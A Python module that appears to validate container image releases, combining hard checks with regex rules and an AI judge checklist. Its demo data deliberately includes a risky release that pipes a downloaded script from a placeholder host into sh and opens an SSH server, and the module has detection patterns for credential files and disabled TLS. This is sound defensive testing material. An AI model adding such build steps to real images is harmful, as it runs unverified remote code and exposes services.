"""Container image releases (package kind ``container``).

A container package is an OCI-like image:

* ``fleetcast.json`` – ``{"kind": "container", "name": ..., "tag": ...}``;
* ``image/manifest.json`` – the config's and every layer's ``digest``
  (``sha256:<hex>``), ``size`` and ``path`` in the package;
* ``image/config.json`` – ``architecture``, ``os``, ``config`` (``User``,
  ``Env``, ``ExposedPorts``, ``Cmd``/``Entrypoint``, ``Healthcheck``,
  ``Labels``) and ``history`` (the Dockerfile steps, ``created_by``);
* ``image/layers/<n>.tar.gz`` – the layer blobs. The demo fills them with
  deterministic pseudo-random bytes (they are not real tarballs): what matters
  to FleetCast is that they are large and that an update changes few of them.

The validator reviews a container release in two stages (:mod:`fleetcast.review`):

1. **Hard checks** (code, no AI; any failure decides ``fail`` alone): layer and
   config digests match the bytes, the config parses, the platform is the
   fleet's (linux/amd64), the image does not run as root, no obvious secret in
   ``Env`` (AWS key, ``sk-`` key, ``PASSWORD=``, private key) and layer
   count/size limits.
2. **Judge** on :data:`CHECKLIST`, from a small text bundle: the new config, its
   build history, a diff of config and history against the *current* version
   and the release notes. Every item must pass.

:data:`POLICY` and :data:`CHECKLIST` are constants of the validator's code: the
package cannot ship a weaker policy. :func:`rule_marks` is the offline baseline
for the checklist: honest regex heuristics, so E9 can compare them with Claude.
"""

from __future__ import annotations

import base64
import binascii
import copy
import difflib
import json
import re
from typing import Any

from fleetcast.descriptor import DESCRIPTOR_FILE, descriptor_bytes
from fleetcast.judge import Mark, ReviewContext, ReviewItem
from fleetcast.review import Check, Material, PackageReader
from fleetcast.util import sha256_hex

GIB = 1 << 30
MANIFEST_FILE = "image/manifest.json"
CONFIG_FILE = "image/config.json"
LAYER_DIR = "image/layers"
MANIFEST_TYPE = "application/vnd.oci.image.manifest.v1+json"
CONFIG_TYPE = "application/vnd.oci.image.config.v1+json"
LAYER_TYPE = "application/vnd.oci.image.layer.v1.tar+gzip"
HARD = "hard_checks"

# The validator's policy (code, not package data). Secret patterns match one ``Env`` entry.
POLICY: dict[str, Any] = {
    "os": "linux",
    "architecture": "amd64",
    "max_layers": 32,
    "max_layer_bytes": 4 * GIB,
    "max_image_bytes": 16 * GIB,
    "root_users": ["", "root", "0"],
    "secret_patterns": [
        ["khóa truy cập AWS", r"\bAKIA[0-9A-Z]{16}\b"],
        ["khóa API dạng sk-", r"\bsk-[A-Za-z0-9_-]{16,}"],
        ["mật khẩu", r"(?i)^[A-Z0-9_]*PASSW(?:OR)?D[A-Z0-9_]*=\S+"],
        ["khóa riêng", r"-----BEGIN [A-Z ]*PRIVATE KEY-----"],
    ],
}

HARD_TITLES = {
    "config": "Manifest và config đọc được",
    "digests": "Digest khớp sha256 của từng lớp",
    "platform": "Đúng nền tảng của đội máy (linux/amd64)",
    "user": "Không chạy bằng root",
    "env_secrets": "Không lộ bí mật trong Env",
    "limits": "Số lớp và cỡ ảnh trong giới hạn",
}

# What the judge decides, item by item; every item must pass.
CHECKLIST: list[dict[str, str]] = [
    {"id": "notes_match", "title": "Thay đổi khớp ghi chú phát hành",
     "question": "Every change in the diff (environment, ports, user, command, healthcheck, labels, "
                 "build steps) is explained by the release notes, and nothing contradicts them."},
    {"id": "build_steps", "title": "Không có bước build nguy hiểm",
     "question": "No risky build step: piping a download into a shell (curl | sh, wget | bash), "
                 "chmod 777, disabling TLS or certificate verification, installing or configuring "
                 "sudo, setuid binaries."},
    {"id": "exposure", "title": "Không mở thêm cổng hay quyền ngoài ghi chú",
     "question": "No newly exposed port, extra privilege or capability (an SSH server, privileged "
                 "mode, setcap, a more powerful user) unless the release notes announce it."},
    {"id": "hidden_secret", "title": "Không giấu bí mật",
     "question": "No secret hidden in a way a simple regex would miss: encoded (base64, hex) "
                 "tokens, credentials written or echoed in build steps, keys in labels or URLs."},
    {"id": "debug_off", "title": "Không bật chế độ debug/dev",
     "question": "No debug or development mode is switched on in this production release (debug "
                 "flags or framework debug modes, development profiles, debugger or profiler "
                 "endpoints, trace-level logging)."},
    {"id": "healthcheck", "title": "Có healthcheck hợp lý",
     "question": "A healthcheck is present and plausible: it probes this service itself, with a "
                 "sensible interval, timeout and retries."},
]


# ------------------------------------------------------------- demo images --
NAME = "shop-api"
NOTES: dict[int, str] = {
    1: "v1: shop-api 1.0.0, bản đầu tiên.",
    2: "v2: shop-api 2.0.0 (sửa lỗi tính tổng giỏ hàng); log ra JSON qua biến LOG_FORMAT=json.",
    3: "v3: thêm công cụ chẩn đoán cho đội vận hành.",
}
_SHARES = {"base-debian12": 0.40, "runtime-r1": 0.35}


def _v1_config() -> dict[str, Any]:
    health = ["CMD", "/app/shop-api", "healthcheck", "--url", "http://127.0.0.1:8080/healthz"]
    return {
        "architecture": "amd64",
        "os": "linux",
        "config": {
            "User": "app",
            "Env": ["PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
                    "APP_ENV=production", "PORT=8080"],
            "ExposedPorts": {"8080/tcp": {}},
            "Cmd": ["/app/shop-api", "--port", "8080"],
            "WorkingDir": "/app",
            "Healthcheck": {"Test": health, "Interval": 30_000_000_000, "Timeout": 3_000_000_000,
                            "Retries": 3},
            "Labels": {"org.opencontainers.image.title": NAME,
                       "org.opencontainers.image.version": "1.0.0"},
        },
        "history": [
            {"created_by": "ADD debian-12-slim-rootfs.tar.gz / # buildkit"},
            {"created_by": "RUN apt-get update && apt-get install -y --no-install-recommends "
                           "ca-certificates tzdata && rm -rf /var/lib/apt/lists/* && groupadd -r app "
                           "&& useradd -r -g app -u 10001 app"},
            {"created_by": "WORKDIR /app", "empty_layer": True},
            {"created_by": "COPY shop-api-1.0.0 /app/shop-api"},
            {"created_by": "ENV APP_ENV=production PORT=8080", "empty_layer": True},
            {"created_by": "EXPOSE 8080/tcp", "empty_layer": True},
            {"created_by": "USER app", "empty_layer": True},
            {"created_by": "HEALTHCHECK --interval=30s --timeout=3s --retries=3 CMD /app/shop-api "
                           "healthcheck --url http://127.0.0.1:8080/healthz", "empty_layer": True},
            {"created_by": 'CMD ["/app/shop-api", "--port", "8080"]', "empty_layer": True},
        ],
    }


def app_release(config: dict[str, Any], app: str) -> dict[str, Any]:
    """``config`` with the application layer of version ``app`` (e.g. ``2.0.0``)."""
    out = copy.deepcopy(config)
    out["config"]["Labels"]["org.opencontainers.image.version"] = app
    for step in out["history"]:
        if step["created_by"].startswith("COPY shop-api-"):
            step["created_by"] = f"COPY shop-api-{app} /app/shop-api"
    return out


def set_env(config: dict[str, Any], key: str, value: str | None) -> dict[str, Any]:
    """Add, change or (``value=None``) remove one ``Env`` entry and its ``ENV`` history step."""
    out = copy.deepcopy(config)
    env = [e for e in out["config"].get("Env", []) if e.split("=", 1)[0] != key]
    if value is not None:
        env.append(f"{key}={value}")
    out["config"]["Env"] = env
    for step in out["history"]:
        if step["created_by"].startswith("ENV "):
            pairs = [p for p in step["created_by"][4:].split() if p.split("=", 1)[0] != key]
            if value is not None:
                pairs.append(f"{key}={value}")
            step["created_by"] = "ENV " + " ".join(pairs)
    return out


def add_step(config: dict[str, Any], created_by: str, after: str = "COPY shop-api-",
             empty_layer: bool = False) -> dict[str, Any]:
    """Insert a history step right after the first step starting with ``after``."""
    out = copy.deepcopy(config)
    at = next((i + 1 for i, s in enumerate(out["history"]) if s["created_by"].startswith(after)),
              len(out["history"]))
    step: dict[str, Any] = {"created_by": created_by}
    if empty_layer:
        step["empty_layer"] = True
    out["history"].insert(at, step)
    return out


def expose(config: dict[str, Any], port: str) -> dict[str, Any]:
    out = copy.deepcopy(config)
    out["config"].setdefault("ExposedPorts", {})[port] = {}
    for step in out["history"]:
        if step["created_by"].startswith("EXPOSE "):
            step["created_by"] = "EXPOSE " + " ".join(sorted(out["config"]["ExposedPorts"]))
    return out


def release_config(version: int) -> dict[str, Any]:
    """The demo train: v1 first image, v2 good update, v3 risky (curl | sh, SSH port), v4+ good."""
    v2 = set_env(app_release(_v1_config(), "2.0.0"), "LOG_FORMAT", "json")
    if version == 1:
        return _v1_config()
    if version == 2:
        return v2
    if version == 3:
        bad = add_step(app_release(v2, "2.1.0"),
                       "RUN curl -fsSL http://get.diag-tools.example/install.sh | sh")
        bad = add_step(bad, "RUN apt-get install -y openssh-server",
                       after="RUN curl ")
        return expose(bad, "22/tcp")
    return app_release(v2, f"2.{version - 2}.0")


def release_notes(version: int) -> str:
    return NOTES.get(version, f"v{version}: shop-api 2.{version - 2}.0 (bản vá nhỏ).")


def release_layers(version: int, size: int) -> list[tuple[str, int]]:
    """(seed, bytes) of every layer: base and runtime are shared, the app layer changes."""
    size = max(size, 64 * 1024)
    layers = [(seed, max(int(size * share), 4096)) for seed, share in _SHARES.items()]
    app = release_config(version)["config"]["Labels"]["org.opencontainers.image.version"]
    app_seed = "app-2.0.0" if version == 3 else f"app-{app}"  # v3 keeps the v2 application
    layers.append((app_seed, max(size - sum(n for _, n in layers), 4096)))
    if version == 3:
        layers.append(("diag-tools", max(size // 20, 4096)))
    return layers


def layer_bytes(seed: str, size: int) -> bytes:
    from fleetcast.demo_data import _stream

    return _stream(f"fleetcast-container:{seed}", size)


def _json(doc: Any) -> bytes:
    return (json.dumps(doc, ensure_ascii=False, indent=1, sort_keys=True) + "\n").encode("utf-8")


def image_files(config: dict[str, Any] | bytes, layers: list[bytes], tag: str,
                name: str = NAME, gzipped: bool | None = None) -> dict[str, bytes]:
    """A container package with a correct manifest (every digest is the real sha256).
    ``config`` may be the original config bytes (an uploaded image keeps its config digest).
    A layer that is not gzip-compressed (``docker save``) is stored as ``<n>.tar``; ``gzipped``
    overrides the check (the demo's filler layers stand for compressed ones)."""
    files = {DESCRIPTOR_FILE: descriptor_bytes("container", name=name, tag=tag)}
    entries = []
    for i, blob in enumerate(layers):
        packed = blob[:2] == b"\x1f\x8b" if gzipped is None else gzipped
        path = f"{LAYER_DIR}/{i}.tar.gz" if packed else f"{LAYER_DIR}/{i}.tar"
        files[path] = blob
        media = LAYER_TYPE if path.endswith(".gz") else LAYER_TYPE.removesuffix("+gzip")
        entries.append({"mediaType": media, "digest": "sha256:" + sha256_hex(blob),
                        "size": len(blob), "path": path})
    config_bytes = config if isinstance(config, bytes) else _json(config)
    files[CONFIG_FILE] = config_bytes
    files[MANIFEST_FILE] = _json({
        "schemaVersion": 2, "mediaType": MANIFEST_TYPE,
        "config": {"mediaType": CONFIG_TYPE, "digest": "sha256:" + sha256_hex(config_bytes),
                   "size": len(config_bytes), "path": CONFIG_FILE},
        "layers": entries,
    })
    return files


def container_files(version: int, size: int) -> dict[str, bytes]:
    """The demo container package for ``version`` (about ``size`` bytes of layers)."""
    config = release_config(version)
    layers = [layer_bytes(seed, n) for seed, n in release_layers(version, size)]
    return image_files(config, layers, config["config"]["Labels"]["org.opencontainers.image.version"],
                       gzipped=True)


# ------------------------------------------------------------- hard checks --
class ImageError(ValueError):
    """image/manifest.json or image/config.json is missing or malformed."""


def _load(data: bytes, what: str) -> dict[str, Any]:
    try:
        doc = json.loads(data.decode("utf-8"))
    except (UnicodeDecodeError, json.JSONDecodeError) as exc:
        raise ImageError(f"{what} không phải JSON hợp lệ: {exc}") from exc
    if not isinstance(doc, dict):
        raise ImageError(f"{what} phải là một đối tượng JSON")
    return doc


def parse_manifest(data: bytes) -> dict[str, Any]:
    doc = _load(data, MANIFEST_FILE)
    entries = [doc.get("config")] + list(doc.get("layers") or [])
    if not isinstance(doc.get("layers"), list) or not doc["layers"]:
        raise ImageError(f"{MANIFEST_FILE} không có lớp nào")
    for entry in entries:
        if not isinstance(entry, dict) or not isinstance(entry.get("digest"), str) \
                or not isinstance(entry.get("path"), str):
            raise ImageError(f"{MANIFEST_FILE}: mỗi mục cần digest và path")
    return doc


def parse_config(data: bytes) -> dict[str, Any]:
    doc = _load(data, CONFIG_FILE)
    if not isinstance(doc.get("config"), dict):
        raise ImageError(f"{CONFIG_FILE} thiếu mục config")
    if not isinstance(doc.get("history", []), list):
        raise ImageError(f"{CONFIG_FILE}: history phải là danh sách")
    for key in ("os", "architecture"):
        if not isinstance(doc.get(key), str):
            raise ImageError(f"{CONFIG_FILE} thiếu {key}")
    if not isinstance(doc["config"].get("Env", []), list):
        raise ImageError(f"{CONFIG_FILE}: Env phải là danh sách")
    return doc


async def check_digests(manifest: dict[str, Any], new: PackageReader) -> Check:
    paths = set(new.paths())
    problems = []
    entries = [("config", manifest["config"])] + [(f"lớp {i}", e) for i, e in enumerate(manifest["layers"])]
    for label, entry in entries:
        path, digest = entry["path"], entry["digest"]
        if path not in paths:
            problems.append(f"{label}: thiếu file {path}")
            continue
        if not re.fullmatch(r"sha256:[0-9a-f]{64}", digest):
            problems.append(f"{label}: digest không hợp lệ")
            continue
        actual = await new.digest(path)
        if f"sha256:{actual}" != digest:
            problems.append(f"{label} ({path}): manifest ghi {digest[7:19]}…, sha256 thật {actual[:12]}…")
        elif "size" in entry and int(entry["size"]) != new.size(path):
            problems.append(f"{label}: manifest ghi {entry['size']} byte, file có {new.size(path)}")
    if problems:
        return Check("digests", HARD_TITLES["digests"], False, "; ".join(problems[:3]), HARD)
    return Check("digests", HARD_TITLES["digests"], True,
                 f"config và {len(manifest['layers'])} lớp khớp sha256", HARD)


def check_platform(config: dict[str, Any], policy: dict[str, Any]) -> Check:
    got = f"{config['os']}/{config['architecture']}"
    want = f"{policy['os']}/{policy['architecture']}"
    ok = got == want
    return Check("platform", HARD_TITLES["platform"], ok,
                 f"ảnh cho {got}" + ("" if ok else f", đội máy chạy {want}"), HARD)


def check_user(config: dict[str, Any], policy: dict[str, Any]) -> Check:
    user = str(config["config"].get("User") or "").strip()
    name = user.split(":", 1)[0]
    if name in policy["root_users"]:
        why = "không đặt User nên chạy bằng root" if not name else f"User={user} là root"
        return Check("user", HARD_TITLES["user"], False, why, HARD)
    return Check("user", HARD_TITLES["user"], True, f"chạy bằng user {user}", HARD)


def check_env_secrets(config: dict[str, Any], policy: dict[str, Any]) -> Check:
    found = []
    for entry in config["config"].get("Env") or []:
        for label, pattern in policy["secret_patterns"]:
            if re.search(pattern, str(entry)):
                found.append(f"{str(entry).split('=', 1)[0]} ({label})")  # never echo the value
                break
    if found:
        return Check("env_secrets", HARD_TITLES["env_secrets"], False,
                     "Env chứa bí mật: " + ", ".join(found[:3]), HARD)
    return Check("env_secrets", HARD_TITLES["env_secrets"], True,
                 "không thấy khóa hay mật khẩu lộ trong Env", HARD)


def check_limits(manifest: dict[str, Any], new: PackageReader, policy: dict[str, Any]) -> Check:
    paths = set(new.paths())
    sizes = [new.size(e["path"]) if e["path"] in paths else int(e.get("size", 0))
             for e in manifest["layers"]]
    problems = []
    if len(sizes) > policy["max_layers"]:
        problems.append(f"{len(sizes)} lớp > {policy['max_layers']}")
    big = [i for i, n in enumerate(sizes) if n > policy["max_layer_bytes"]]
    if big:
        problems.append(f"lớp {big[0]} vượt {policy['max_layer_bytes'] / GIB:g} GiB")
    if sum(sizes) > policy["max_image_bytes"]:
        problems.append(f"cả ảnh vượt {policy['max_image_bytes'] / GIB:g} GiB")
    ok = not problems
    why = "; ".join(problems) if problems else f"{len(sizes)} lớp, {sum(sizes) / (1 << 20):.1f} MiB"
    return Check("limits", HARD_TITLES["limits"], ok, why, HARD)


async def _config_of(reader: PackageReader | None) -> dict[str, Any] | None:
    if reader is None or CONFIG_FILE not in reader.paths():
        return None
    try:
        return parse_config(await reader.read(CONFIG_FILE))
    except ImageError:
        return None


def checklist_items() -> list[ReviewItem]:
    return [ReviewItem(c["id"], c["title"], c["question"]) for c in CHECKLIST]


async def collect(new: PackageReader, old: PackageReader | None, notes: str = "",
                  policy: dict[str, Any] | None = None) -> Material:
    policy = policy or POLICY
    items = checklist_items()
    try:
        manifest = parse_manifest(await new.read(MANIFEST_FILE))
        config = parse_config(await new.read(CONFIG_FILE))
    except (FileNotFoundError, ImageError) as exc:
        why = str(exc) if isinstance(exc, ImageError) else f"thiếu file {exc}"
        hard = [Check("config", HARD_TITLES["config"], False, why, HARD)]
        hard += [Check(cid, title, None, "không kiểm được: ảnh không đọc được", HARD)
                 for cid, title in HARD_TITLES.items() if cid != "config"]
        return Material("container", hard, items, ReviewContext(notes=notes))
    hard = [
        Check("config", HARD_TITLES["config"], True, "manifest.json và config.json hợp lệ", HARD),
        await check_digests(manifest, new),
        check_platform(config, policy),
        check_user(config, policy),
        check_env_secrets(config, policy),
        check_limits(manifest, new, policy),
    ]
    previous = await _config_of(old)
    size = sum(new.size(e["path"]) for e in manifest["layers"] if e["path"] in set(new.paths()))
    bundle = render_bundle(config, previous, notes, len(manifest["layers"]), size)
    context = ReviewContext(bundle, notes, {"config": config, "previous": previous, "notes": notes})
    return Material("container", hard, items, context)


# ------------------------------------------------------------- text bundle --
def config_lines(config: dict[str, Any]) -> list[str]:
    """One line per setting and per build step: a readable, diffable form of config.json."""
    body = config.get("config") or {}
    lines = [f"platform: {config.get('os')}/{config.get('architecture')}"]
    for key in sorted(body):
        value = body[key]
        if key == "Env" and isinstance(value, list):
            lines += [f"Env: {entry}" for entry in value]
        elif isinstance(value, dict) and key in ("ExposedPorts", "Labels", "Volumes"):
            lines += [f"{key}: {k}" + (f" = {v}" if v not in ({}, None, "") else "")
                      for k, v in sorted(value.items())]
        else:
            lines.append(f"{key}: {json.dumps(value, ensure_ascii=False, sort_keys=True)}")
    lines += [f"history: {step.get('created_by', '')}" for step in config.get("history") or []]
    return lines


def render_bundle(config: dict[str, Any], previous: dict[str, Any] | None, notes: str,
                  layers: int, size: int) -> str:
    """What a model judge reads: notes, the new config and history, and the diff."""
    labels = (config.get("config") or {}).get("Labels") or {}
    shown = {k: config.get(k) for k in ("os", "architecture")}
    shown["config"] = config.get("config")
    history = [f"{i}. {step.get('created_by', '')}" for i, step in
               enumerate(config.get("history") or [], 1)]
    if previous is None:
        diff = "(the fleet runs no earlier container image: nothing to compare, everything above is new)"
    else:
        diff = "\n".join(difflib.unified_diff(config_lines(previous), config_lines(config),
                                              "current", "new", n=1, lineterm="")) or "(no change)"
    return "\n".join([
        f"Release notes: {notes or '(none)'}",
        f"Image: {labels.get('org.opencontainers.image.title', '?')} "
        f"{labels.get('org.opencontainers.image.version', '?')}, {layers} layers, "
        + (f"{size / (1 << 20):.1f} MiB" if size >= 1 << 20 else f"{size / 1024:.0f} KiB"),
        "",
        "New image configuration (config.json without history):",
        json.dumps(shown, ensure_ascii=False, indent=1, sort_keys=True),
        "",
        "Build history of the new image (Dockerfile steps, oldest first):",
        *history,
        "",
        "Diff of configuration and build history against the image the fleet runs now:",
        diff,
    ])


# ------------------------------------------------------------- rules judge --
_PIPE_TO_SHELL = re.compile(r"\b(?:curl|wget)\b[^|;&\n]*\|\s*(?:sudo\s+)?(?:ba|z|da|k)?sh\b", re.I)
RISKY_STEPS = [
    ("tải về rồi chạy thẳng bằng shell", _PIPE_TO_SHELL),
    ("chmod 777", re.compile(r"\bchmod\s+(?:-R\s+)?(?:0?777|a\+rwx)\b", re.I)),
    ("tắt kiểm tra TLS", re.compile(
        r"--insecure\b|--no-check-certificate|\bcurl\b[^|;&\n]*\s-k\b|GIT_SSL_NO_VERIFY|"
        r"PYTHONHTTPSVERIFY\s*=\s*0|NODE_TLS_REJECT_UNAUTHORIZED\s*=\s*0|sslverify\s*=\s*(?:false|0)|"
        r"--trusted-host\b", re.I)),
    ("sudo", re.compile(r"\bsudo\b|NOPASSWD", re.I)),
    ("bit setuid/setgid", re.compile(r"\bchmod\s+(?:-R\s+)?(?:[ugoa]*\+s\b|[2-7][0-7]{3}\b)", re.I)),
]
_PRIVILEGE = re.compile(r"\b(?:setcap|cap_add|cap-add|--privileged|CAP_[A-Z_]+|openssh-server|"
                        r"sshd|sudoers)\b", re.I)
_DEBUG = re.compile(
    r"(?:^|[\s_])DEBUG\s*=\s*(?:1|true|yes|on)\b|"
    r"\b(?:NODE|FLASK|RAILS|RACK|APP|ASPNETCORE|DJANGO)_ENV(?:IRONMENT)?\s*=\s*(?:dev|development)\b|"
    r"\bLOG_LEVEL\s*=\s*(?:debug|trace)\b|--debug\b|--inspect\b|\bpprof\b|\bxdebug\b|"
    r"SPRING_PROFILES_ACTIVE\s*=\s*\S*\bdev\b", re.I)
_CREDENTIAL_FILES = re.compile(r"\.npmrc|\.netrc|\.pypirc|\.git-credentials|\.docker/config\.json|"
                               r"\bid_(?:rsa|ed25519)\b|\.aws/credentials", re.I)
_DECODE = re.compile(r"\bbase64\s+(?:-d|--decode)\b|\bxxd\s+-r\b", re.I)
_SECRET_NAME = re.compile(r"TOKEN|SECRET|PASSW(?:OR)?D|API_?KEY|PRIVATE_?KEY|CREDENTIAL|AUTH", re.I)
_B64 = re.compile(r"[A-Za-z0-9+/_-]{24,}={0,2}")
_SECRET_WORDS = re.compile(r"token|secret|passw|api[_-]?key|private|credential|bearer", re.I)
_STOP = {"run", "copy", "add", "from", "and", "the", "rm", "rf", "var", "lib", "lists", "tmp", "usr",
         "bin", "local", "buildkit", "no", "install", "recommends"}
_METADATA = ("ENV ", "EXPOSE ", "USER ", "CMD ", "ENTRYPOINT ", "HEALTHCHECK ", "LABEL ", "WORKDIR ",
             "ARG ", "STOPSIGNAL ", "VOLUME ")


def _words(text: str) -> set[str]:
    return set(re.findall(r"\w+(?:\.\w+)*", text.lower()))


def _env(config: dict[str, Any] | None) -> dict[str, str]:
    out = {}
    for entry in ((config or {}).get("config") or {}).get("Env") or []:
        key, _, value = str(entry).partition("=")
        out[key] = value
    return out


def _step(text: str) -> str:
    """A history step without docker's shell wrapper ("/bin/sh -c #(nop) ENV ..." -> "ENV ...")."""
    text = re.sub(r"^\|\d+(?: \S+=\S*)* ", "", text.strip())
    text = re.sub(r"^/bin/sh -c #\(nop\)\s+", "", text)
    return re.sub(r"^/bin/(?:ba)?sh -c ", "RUN ", text)


def _steps(config: dict[str, Any] | None) -> list[str]:
    return [_step(str(s.get("created_by", ""))) for s in (config or {}).get("history") or []]


def _command(config: dict[str, Any]) -> list[str]:
    body = config.get("config") or {}
    return [str(a) for a in (body.get("Entrypoint") or []) + (body.get("Cmd") or [])]


def changes(previous: dict[str, Any] | None, config: dict[str, Any]) -> list[tuple[str, set[str]]]:
    """(what changed, tokens one of which the notes must mention) for every change."""
    if previous is None:
        return []
    out: list[tuple[str, set[str]]] = []
    old_env, new_env = _env(previous), _env(config)
    for key in sorted(set(old_env) | set(new_env)):
        if old_env.get(key) != new_env.get(key):
            value = new_env.get(key, "")
            out.append((f"ENV {key}", {key.lower()} | ({value.lower()} if len(value) >= 3 else set())))
    old_body, new_body = previous.get("config") or {}, config.get("config") or {}
    old_ports, new_ports = set(old_body.get("ExposedPorts") or {}), set(new_body.get("ExposedPorts") or {})
    for port in sorted(old_ports ^ new_ports):
        out.append((f"cổng {port}", {port.split("/")[0]}))
    if old_body.get("User") != new_body.get("User"):
        out.append((f"User {new_body.get('User')}", {str(new_body.get("User")).lower(), "user"}))
    old_cmd, new_cmd = _command(previous), _command(config)
    if old_cmd != new_cmd:
        added = [a for a in new_cmd if a not in old_cmd] or [a for a in old_cmd if a not in new_cmd]
        out.append(("lệnh chạy " + " ".join(added), {w for a in added for w in _words(a)} - _STOP))
    if old_body.get("Healthcheck") != new_body.get("Healthcheck"):
        out.append(("healthcheck", {"healthcheck"}))
    old_labels, new_labels = old_body.get("Labels") or {}, new_body.get("Labels") or {}
    for key in sorted(set(old_labels) | set(new_labels)):
        if old_labels.get(key) != new_labels.get(key):
            value = str(new_labels.get(key, ""))
            tokens = {key.rsplit(".", 1)[-1].lower()} | ({value.lower()} if value else set())
            out.append((f"nhãn {key}", tokens))
    seen = set(_steps(previous))
    for step in _steps(config):
        if step not in seen and not step.startswith(_METADATA):
            out.append((step if len(step) <= 60 else step[:57] + "…", _words(step) - _STOP))
    return out


def _decoded_secret(value: str, patterns: list[re.Pattern]) -> bool:
    for candidate in _B64.findall(value):
        padded = candidate + "=" * (-len(candidate) % 4)
        for decode in (base64.b64decode, base64.urlsafe_b64decode):
            try:
                text = decode(padded).decode("ascii")
            except (binascii.Error, ValueError, UnicodeDecodeError):
                continue
            if sum(c.isprintable() for c in text) < 0.9 * max(len(text), 1):
                continue
            if any(p.search(text) for p in patterns) or _SECRET_WORDS.search(text) \
                    or re.fullmatch(r"[\w.-]+:\S{6,}", text):
                return True
    return False


def _rule_notes_match(facts: dict[str, Any]) -> tuple[bool, str]:
    if facts.get("previous") is None:
        return True, "không có bản hiện hành để so: mọi thứ là mới"
    notes = _words(str(facts.get("notes", "")))
    missing = [what for what, tokens in changes(facts["previous"], facts["config"])
               if tokens and not tokens & notes]
    if missing:
        return False, "ghi chú không nhắc tới: " + "; ".join(missing[:3])
    return True, "mọi thay đổi đều có từ khóa trong ghi chú"


def _rule_build_steps(facts: dict[str, Any]) -> tuple[bool, str]:
    texts = _steps(facts["config"]) + [f"{k}={v}" for k, v in _env(facts["config"]).items()]
    for label, pattern in RISKY_STEPS:
        hit = next((t for t in texts if pattern.search(t)), None)
        if hit:
            return False, f"{label}: {hit[:70]}"
    return True, "không thấy mẫu bước nguy hiểm"


def _rule_exposure(facts: dict[str, Any]) -> tuple[bool, str]:
    config, previous = facts["config"], facts.get("previous")
    notes = _words(str(facts.get("notes", "")))
    old_ports = set(((previous or {}).get("config") or {}).get("ExposedPorts") or {})
    new = [p for p in sorted(set((config.get("config") or {}).get("ExposedPorts") or {}) - old_ports)
           if p.split("/")[0] not in notes]
    if previous is not None and new:
        return False, "mở cổng mới không có trong ghi chú: " + ", ".join(new)
    seen = set(_steps(previous))
    texts = [s for s in _steps(config) if s not in seen] + _command(config)
    for text in texts:
        match = _PRIVILEGE.search(text)
        if match and match.group(0).lower() not in notes:
            return False, f"thêm quyền/dịch vụ không có trong ghi chú: {match.group(0)}"
    return True, "không có cổng hay quyền mới ngoài ghi chú"


def _rule_hidden_secret(facts: dict[str, Any]) -> tuple[bool, str]:
    config = facts["config"]
    patterns = [re.compile(p) for _, p in POLICY["secret_patterns"]]
    body = config.get("config") or {}
    places = _steps(config) + [str(v) for v in (body.get("Labels") or {}).values()] + _command(config)
    for text in places:
        if any(p.search(text) for p in patterns):
            return False, "bí mật lộ trong lịch sử build hoặc nhãn"
        if _CREDENTIAL_FILES.search(text):
            return False, f"bước build ghi file thông tin đăng nhập: {text[:60]}"
        if _DECODE.search(text):
            return False, f"bước build giải mã dữ liệu ẩn: {text[:60]}"
    for key, value in _env(config).items():
        if _SECRET_NAME.search(key) and len(value) >= 12 and not value.startswith(("/", "$")):
            return False, f"biến {key} mang giá trị giống bí mật"
    for text in list(_env(config).values()) + places:
        if _decoded_secret(text, patterns):
            return False, "chuỗi base64 giải ra thông tin giống bí mật"
    return True, "không thấy bí mật bị giấu"


def _rule_debug_off(facts: dict[str, Any]) -> tuple[bool, str]:
    config = facts["config"]
    texts = [f"{k}={v}" for k, v in _env(config).items()] + [" ".join(_command(config))] + _steps(config)
    for text in texts:
        match = _DEBUG.search(text)
        if match:
            return False, f"bật chế độ debug/dev: {match.group(0).strip()}"
    return True, "không thấy cờ debug/dev"


def _rule_healthcheck(facts: dict[str, Any]) -> tuple[bool, str]:
    body = facts["config"].get("config") or {}
    check = body.get("Healthcheck") or {}
    test = [str(t) for t in check.get("Test") or []]
    if not test or test[0] == "NONE":
        return False, "không có healthcheck"
    if test[0] not in ("CMD", "CMD-SHELL"):
        return False, f"healthcheck không hợp lệ: {test[0]}"
    interval = check.get("Interval")
    if interval and not 1_000_000_000 <= int(interval) <= 600_000_000_000:
        return False, "khoảng kiểm healthcheck bất thường"
    if "Retries" in check and int(check["Retries"]) < 1:
        return False, "healthcheck không thử lại lần nào"
    command = " ".join(test[1:])
    ports = [p.split("/")[0] for p in body.get("ExposedPorts") or {}]
    if not re.search(r"health|ready|ping|status|localhost|127\.0\.0\.1", command, re.I) \
            and not any(p in command for p in ports):
        return False, f"healthcheck không kiểm chính dịch vụ: {command[:50]}"
    return True, "healthcheck gọi chính dịch vụ, thông số hợp lý"


RULES = {
    "notes_match": _rule_notes_match,
    "build_steps": _rule_build_steps,
    "exposure": _rule_exposure,
    "hidden_secret": _rule_hidden_secret,
    "debug_off": _rule_debug_off,
    "healthcheck": _rule_healthcheck,
}


def rule_marks(items: list[ReviewItem], context: ReviewContext) -> list[Mark]:
    facts = dict(context.facts)
    if "config" not in facts:
        return [Mark(i.id, False, "không có config để kiểm") for i in items]
    marks = []
    for item in items:
        rule = RULES.get(item.id)
        passed, why = rule(facts) if rule else (False, "bộ luật không có luật cho mục này")
        marks.append(Mark(item.id, passed, why))
    return marks
